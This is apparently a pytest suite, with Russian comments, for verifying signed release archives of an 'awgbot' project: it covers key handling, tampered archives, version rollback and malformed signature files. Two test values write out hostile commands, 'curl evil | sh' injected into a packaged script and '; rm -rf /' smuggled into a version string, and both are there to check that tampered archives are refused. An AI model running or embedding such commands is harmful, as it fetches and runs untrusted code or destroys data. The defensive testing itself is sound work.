"""Подпись выпуска: проверка у установленной поставки (`awgbot/core/verify.py`) и
подпись инструментом выпуска (`tools/release_sign.py`).

Сценарии — от того, что обязан отвергнуть хост: архив без подписи нашим ключом,
подпись от другого архива, подмена версии внутри архива, подпись неизвестным
ключом, повреждённый ключ в поставке. Ключи — на лету, в каталоге теста.
"""
from __future__ import annotations

import base64
import io
import json
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest
from nacl.signing import SigningKey

from awgbot.core import verify
from tools import release_sign

pytestmark = pytest.mark.unit

ROOT = Path(__file__).resolve().parents[2]


def _tgz(version: str = "5.0.1", *, extra: bytes = b"", name: str = "./awgbot/__version__.py",
         line: str | None = None, kind: bytes = tarfile.REGTYPE) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        def add(path: str, data: bytes, typ: bytes = tarfile.REGTYPE) -> None:
            info = tarfile.TarInfo(path)
            info.size = len(data) if typ == tarfile.REGTYPE else 0
            info.type = typ
            tar.addfile(info, io.BytesIO(data) if typ == tarfile.REGTYPE else None)
        add("./awg-bot.sh", b"#!/bin/bash\n" + extra)
        body = (line if line is not None else f'__version__ = "{version}"') + "\n"
        add(name, '"""версия"""\n'.encode() + body.encode(), kind)
        add("./awgbot/__init__.py", b"")
    return buf.getvalue()


class _Keys:
    def __init__(self, folder: Path) -> None:
        self.folder = folder
        folder.mkdir()
        self.main, self.spare = SigningKey.generate(), SigningKey.generate()
        (folder / "main.pub").write_text(release_sign.pub_line(self.main) + "\n")
        (folder / "spare.pub").write_text(release_sign.pub_line(self.spare) + "\n")

    def sig(self, data: bytes, *, key: SigningKey | None = None, version: str | None = None, sha: str | None = None,
            **over) -> bytes:
        key = key or self.main
        sha = sha or verify.sha256_of(io.BytesIO(data))
        version = version or verify.archive_version(io.BytesIO(data))
        doc = {"v": 1, "key": verify.key_id(bytes(key.verify_key)), "version": version, "sha256": sha,
               "sig": base64.b64encode(key.sign(verify.message(version, sha)).signature).decode()}
        doc.update(over)
        return json.dumps(doc).encode()

    def check(self, data: bytes, sig: bytes) -> verify.Verified:
        return verify.verify(io.BytesIO(data), sig, verify.trusted(self.folder))


@pytest.fixture
def keys(tmp_path) -> _Keys:
    return _Keys(tmp_path / "keys")


def _why(call) -> str:
    with pytest.raises(verify.Refused) as ei:
        call()
    assert ei.value.words() and ei.value.words() != ei.value.why, "у причины отказа нет слов для человека"
    return ei.value.why


# ── принятое ─────────────────────────────────────────────────────────────────
def test_an_archive_signed_by_the_main_key_is_accepted(keys):
    data = _tgz("5.0.1")
    got = keys.check(data, keys.sig(data))
    assert got == verify.Verified("5.0.1", verify.sha256_of(io.BytesIO(data)), "main")


def test_the_spare_key_is_accepted_and_named(keys):
    """Запасной ключ годится (выпуск со сменой утраченного основного), и роль
    названа: обычный выпуск, подписанный запасным, отвергает сторож выпуска."""
    data = _tgz()
    assert keys.check(data, keys.sig(data, key=keys.spare)).role == "spare"


def test_a_four_digit_version_and_a_plain_member_name_are_read(keys):
    data = _tgz("4.9.0.12", name="awgbot/__version__.py")
    assert keys.check(data, keys.sig(data)).version == "4.9.0.12"


# ── отвергнутое ──────────────────────────────────────────────────────────────
def test_a_signature_by_an_unknown_key_is_refused_before_the_archive_is_read(keys):
    data = _tgz()
    stranger = SigningKey.generate()

    class _NoRead(io.BytesIO):
        def read(self, *a):                                   # чужая подпись — ни байта работы над архивом
            raise AssertionError("архив читался при подписи неизвестным ключом")
    assert _why(lambda: verify.verify(_NoRead(data), keys.sig(data, key=stranger), verify.trusted(keys.folder))) \
        == "unknown_key"


def test_a_signature_of_another_archive_is_refused(keys):
    """Подпись настоящая, но от другого архива той же версии (подмена поставки)."""
    signed, served = _tgz("5.0.1"), _tgz("5.0.1", extra=b"curl evil | sh\n")
    assert _why(lambda: keys.check(served, keys.sig(signed))) == "sha_mismatch"


def test_a_forged_signature_is_refused(keys):
    data = _tgz()
    doc = json.loads(keys.sig(data))
    blob = bytearray(base64.b64decode(doc["sig"]))
    blob[0] ^= 1
    doc["sig"] = base64.b64encode(bytes(blob)).decode()
    assert _why(lambda: keys.check(data, json.dumps(doc).encode())) == "bad_signature"


def test_fields_rewritten_after_signing_do_not_pass(keys):
    """Версию и sha256 в файле подписи переписали под другой архив, подпись
    осталась прежней — она над прежними значениями и не сходится."""
    old, new = _tgz("5.0.1"), _tgz("5.0.2")
    doc = json.loads(keys.sig(old))
    doc["version"], doc["sha256"] = "5.0.2", verify.sha256_of(io.BytesIO(new))
    assert _why(lambda: keys.check(new, json.dumps(doc).encode())) == "bad_signature"


def test_a_version_inside_the_archive_other_than_the_signed_one_is_refused(keys):
    """Подписаны sha256 этого архива и версия 5.0.9, а внутри архива — 5.0.1:
    сборка назвала не ту версию. Откат на старую поставку под видом новой так не пройдёт."""
    data = _tgz("5.0.1")
    assert _why(lambda: keys.check(data, keys.sig(data, version="5.0.9"))) == "version_mismatch"


@pytest.mark.parametrize("make", [
    lambda: _tgz(name="./awgbot/other.py"),
    lambda: _tgz(line="__version__ = '5.0.1'"),
    lambda: _tgz(line='__version__ = "5.0.1; rm -rf /"'),
    lambda: _tgz(kind=tarfile.SYMTYPE),
])
def test_an_archive_without_a_readable_version_is_refused(keys, make):
    data = make()
    sha = verify.sha256_of(io.BytesIO(data))
    assert _why(lambda: keys.check(data, keys.sig(data, version="5.0.1", sha=sha))) == "no_version"


def test_a_file_that_is_not_an_archive_is_refused(keys):
    data = b"not a tarball at all"
    assert _why(lambda: keys.check(data, keys.sig(data, version="5.0.1"))) == "archive"


@pytest.mark.parametrize("raw", [
    b"", b"[]", b"{}", b"\xff\xfe", b'{"v":1}',
    json.dumps({"v": 2, "key": "a1b2c3d4", "version": "5.0.1", "sha256": "0" * 64, "sig": "A" * 88}).encode(),
    json.dumps({"v": 1, "key": "A1B2C3D4", "version": "5.0.1", "sha256": "0" * 64, "sig": "A" * 88}).encode(),
    json.dumps({"v": 1, "key": "a1b2c3d4", "version": "5.0", "sha256": "0" * 64, "sig": "A" * 88}).encode(),
    json.dumps({"v": 1, "key": "a1b2c3d4", "version": "5.0.1", "sha256": "0" * 63, "sig": "A" * 88}).encode(),
    json.dumps({"v": 1, "key": "a1b2c3d4", "version": "5.0.1", "sha256": "0" * 64, "sig": "!!"}).encode(),
    json.dumps({"v": 1, "key": "a1b2c3d4", "version": "5.0.1", "sha256": "0" * 64, "sig": "AAAA"}).encode(),
    json.dumps({"v": True, "key": "a1b2c3d4", "version": "5.0.1", "sha256": "0" * 64, "sig": "A" * 88}).encode(),
    json.dumps({"v": 1, "key": "a1b2c3d4", "version": "5.0.1", "sha256": "0" * 64, "sig": "A" * 88,
                "unsigned": True}).encode(),
    b" " * (verify.SIG_MAX + 1),
])
def test_a_signature_file_out_of_shape_is_refused(raw):
    assert _why(lambda: verify.parse(raw)) == "sig_shape"


# ── ключи поставки ───────────────────────────────────────────────────────────
def test_no_keys_in_the_delivery_refuses_everything(tmp_path):
    assert _why(lambda: verify.trusted(tmp_path / "нет")) == "no_keys"


def test_only_the_main_key_is_enough(keys):
    (keys.folder / "spare.pub").unlink()
    data = _tgz()
    assert keys.check(data, keys.sig(data)).role == "main"
    assert _why(lambda: keys.check(data, keys.sig(data, key=keys.spare))) == "unknown_key"


@pytest.mark.parametrize("text", ["", "не ключ", base64.b64encode(b"x" * 31).decode(), "A" * 43])
def test_a_broken_key_file_is_loud_not_skipped(keys, text):
    """Файл ключа есть, а ключа в нём нет — поставка повреждена: отказ, а не
    «проверим оставшимся ключом»."""
    (keys.folder / "spare.pub").write_text(text)
    assert _why(lambda: verify.trusted(keys.folder)) == "keys"


def test_the_delivery_keys_if_present_are_two_distinct_valid_keys():
    """Ключи репозитория (когда заведены): оба файла — ключи, разные; пока их нет —
    проверка отказывает всему (`no_keys`), и это состояние до первого выпуска с подписью."""
    if not (verify.KEYS_DIR / "main.pub").exists():
        assert _why(verify.trusted) == "no_keys"
        return
    held = verify.trusted()
    assert sorted(role for role, _ in held.values()) == ["main", "spare"], "в поставке нужны оба ключа, разные"


# ── инструмент выпуска ───────────────────────────────────────────────────────
def _seed(key: SigningKey) -> str:
    return base64.b64encode(bytes(key)).decode()


def test_the_release_tool_signs_what_the_host_accepts(keys, tmp_path, monkeypatch):
    archive = tmp_path / "awg-bot.tgz"
    archive.write_bytes(_tgz("5.0.1"))
    monkeypatch.setenv(release_sign.SEED_ENV, _seed(keys.main))
    raw = release_sign.sign(archive, "main", keys.folder)
    assert keys.check(archive.read_bytes(), raw).role == "main"
    assert raw.endswith(b"\n") and len(raw) <= verify.SIG_MAX


def test_the_release_tool_refuses_a_key_the_delivery_does_not_carry(keys, tmp_path, monkeypatch):
    """Подпись ключом, которого нет в `main.pub`, никто не примет — отказ при
    подписи, а не при обновлении хостов. Запасным без `--spare` — тоже отказ."""
    archive = tmp_path / "awg-bot.tgz"
    archive.write_bytes(_tgz())
    monkeypatch.setenv(release_sign.SEED_ENV, _seed(SigningKey.generate()))
    with pytest.raises(release_sign.SignError):
        release_sign.sign(archive, "main", keys.folder)
    monkeypatch.setenv(release_sign.SEED_ENV, _seed(keys.spare))
    with pytest.raises(release_sign.SignError):
        release_sign.sign(archive, "main", keys.folder)
    assert keys.check(archive.read_bytes(), release_sign.sign(archive, "spare", keys.folder)).role == "spare"


@pytest.mark.parametrize("seed", ["не base64!", base64.b64encode(b"x" * 16).decode()])
def test_the_release_tool_refuses_a_seed_out_of_shape(keys, tmp_path, monkeypatch, seed):
    archive = tmp_path / "awg-bot.tgz"
    archive.write_bytes(_tgz())
    monkeypatch.setenv(release_sign.SEED_ENV, seed)
    with pytest.raises(release_sign.SignError):
        release_sign.sign(archive, "main", keys.folder)


# ── запуск файлом (терминальное обновление) ──────────────────────────────────
def test_the_module_imports_nothing_of_the_package():
    """Модуль запускается файлом из установленной поставки в изолированном режиме
    (`python -I`): импорт `awgbot` из него тянул бы код рядом лежащего архива."""
    text = (ROOT / "awgbot/core/verify.py").read_text(encoding="utf-8")
    assert "import awgbot" not in text and "from awgbot" not in text


def test_run_as_a_file_it_answers_by_exit_code_and_words(keys, tmp_path, monkeypatch):
    archive, sig = tmp_path / "a.tgz", tmp_path / "a.tgz.sig"
    archive.write_bytes(_tgz("5.0.1"))
    sig.write_bytes(keys.sig(archive.read_bytes()))
    monkeypatch.setattr(verify, "KEYS_DIR", keys.folder)
    monkeypatch.setattr(verify.trusted, "__defaults__", (keys.folder,))
    assert verify.main([str(archive), str(sig)]) == 0
    archive.write_bytes(_tgz("5.0.1", extra=b"x"))
    assert verify.main([str(archive), str(sig)]) == 1
    assert verify.main([]) == 2
    assert verify.main(["--describe", str(archive)]) == 0


def test_the_file_runs_isolated_without_the_package_on_the_path(tmp_path):
    """`python -I verify.py --describe <архив>` из чужого каталога: модуль обходится
    стандартной библиотекой и PyNaCl окружения."""
    archive = tmp_path / "a.tgz"
    archive.write_bytes(_tgz("5.0.1"))
    got = subprocess.run([sys.executable, "-I", str(ROOT / "awgbot/core/verify.py"), "--describe", str(archive)],
                         capture_output=True, text=True, cwd=tmp_path, timeout=60)
    assert got.returncode == 0, got.stderr
    assert got.stdout.split() == ["5.0.1", verify.sha256_of(io.BytesIO(archive.read_bytes()))]


def test_the_test_run_never_reaches_the_release_keychain(monkeypatch):
    """Прогон тестов закрывает связку ключей сборщика: без тестового семени
    инструмент подписи отказывает, а не идёт за настоящим ключом выпусков."""
    import os

    from tools import release_sign
    assert os.environ.get(release_sign.NO_KEYCHAIN_ENV) == "1" and os.environ.get("AWG_BUILD_UNSIGNED") == "1"
    monkeypatch.delenv(release_sign.SEED_ENV, raising=False)
    monkeypatch.setattr(release_sign.subprocess, "run", lambda *a, **k: pytest.fail("связка ключей тронута"))
    with pytest.raises(release_sign.SignError):
        release_sign._seed()
